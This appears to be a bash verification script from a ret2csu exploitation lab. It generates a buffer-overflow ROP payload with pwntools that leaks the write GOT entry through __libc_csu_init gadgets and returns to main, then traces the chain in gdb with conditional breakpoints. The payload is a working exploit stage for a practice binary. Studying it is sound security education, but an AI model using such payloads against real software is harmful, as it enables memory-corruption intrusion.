#!/bin/bash
# 在 gdb 中单步观察 ret2csu gadget 链：寄存器取值、rbx/rbp 循环控制、
# rdi 低 32 位零扩展、call 返回后 0x38 字节栈平衡与最终 ret 目标。
# 需要 gdb；输出重定向到 ../assets/run_gdb_gadgets.log
set -uo pipefail
echo '$ bash tools/verify_gdb.sh'
cd "$(dirname "$0")/.." || exit 1
WORK_DIR="$(mktemp -d)"
trap 'rm -rf -- "$WORK_DIR"' EXIT
STAGE1="$WORK_DIR/stage1_gdb.bin"
GDB_SCRIPT="$WORK_DIR/ret2csu_verify.gdb"

# 1) 生成 gdb 用的第一阶段 payload：
#    write(1, write_got, 8) 并回到 main；故意把 r15 高位置 1，验证 edi 赋值会清零高 32 位
STAGE1="$STAGE1" python3 - <<'PY'
import os
from pwn import p64
WRITE_GOT = 0x601018
MAIN = 0x400587
CSU_CALL = 0x400600
CSU_POP = 0x40061a
r15 = 0xdeadbeef00000001          # 高 32 位非零；mov edi,r15d 后 rdi 应为 0x1
payload = b'A' * 0x80 + b'B' * 8 + p64(CSU_POP)
payload += p64(0) + p64(1) + p64(WRITE_GOT) + p64(8) + p64(WRITE_GOT) + p64(r15)
payload += p64(CSU_CALL) + b'C' * 0x38 + p64(MAIN)
assert len(payload) == 0x108
path = os.environ['STAGE1']
with open(path, 'wb') as f:
    f.write(payload)
print('[gen] %s %d bytes, r15=%#x' % (path, len(payload), r15))
PY

# 2) gdb 命令。断点均加条件，只看我们 payload 进入 gadget 链的那一次，
#    忽略程序正常启动时 __libc_start_main -> __libc_csu_init 的执行。
cat > "$GDB_SCRIPT" <<'GDB'
set pagination off
set confirm off
set debuginfod enabled off
set disassembly-flavor intel
file ./level5

echo \n===== 1) __libc_csu_init 完整反汇编 =====\n
disassemble __libc_csu_init
echo \n===== 2) 两个 gadget 入口的逐条指令 =====\n
x/5i 0x400600
x/7i 0x40061a

echo \n===== 3) 运行第一阶段 payload, 在关键位置打印寄存器 =====\n
break *0x40061a if *(unsigned long*)($rsp+0x10) == 0x601018
commands
silent
printf "\n[0x40061a] pop 段入口(执行 6 次 pop 前): rsp=%p\n", $rsp
printf "  栈上依次为 rbx,rbp,r12,r13,r14,r15,ret:\n"
x/8gx $rsp
continue
end

break *0x400600 if $r12 == 0x601018
commands
silent
printf "\n[0x400600] call 段入口(6 次 pop 之后): rbx=%#lx rbp=%#lx r12=%#lx r13=%#lx r14=%#lx r15=%#lx rsp=%p\n", $rbx, $rbp, $r12, $r13, $r14, $r15, $rsp
continue
end

break *0x400609 if $r12 == 0x601018
commands
silent
printf "\n[0x400609] 即将 call: rdx=%#lx rsi=%#lx rdi=%#lx  (此时 r15=%#lx, 高 32 位已被 mov edi,r15d 清零)\n", $rdx, $rsi, $rdi, $r15
continue
end

break *0x40060d if $r12 == 0x601018
commands
silent
printf "\n[0x40060d] write 返回后: rbx=%#lx rbp=%#lx\n", $rbx, $rbp
continue
end

break *0x400614 if $r12 == 0x601018
commands
silent
printf "\n[0x400614] cmp rbx,rbp 之后: rbx=%#lx rbp=%#lx ZF=%d (相等则 jne 不跳, 循环不重复)\n", $rbx, $rbp, ($eflags >> 6) & 1
continue
end

break *0x400616 if $r12 == 0x601018
commands
silent
printf "\n[0x400616] 收尾: add rsp,8 + 6 次 pop (共 0x38 字节), 当前 rsp=%p\n", $rsp
continue
end

break *0x400624 if *(unsigned long*)$rsp == 0x400587
commands
silent
printf "\n[0x400624] 最终 ret 前: rsp=%p, [rsp]=%#lx -> 返回目标 main(0x400587)\n", $rsp, *(unsigned long*)$rsp
continue
end

run < @STAGE1@ > /dev/null

echo \n===== 4) 程序停止原因（第一阶段返回 main 后, main 再次 read 遇到 stdin EOF, 最终在垃圾 rbp 上崩溃, 属预期）=====\n
info program
bt 3
quit
GDB

sed -i "s|@STAGE1@|$STAGE1|g" "$GDB_SCRIPT"
gdb --batch -x "$GDB_SCRIPT" ./level5 2>&1
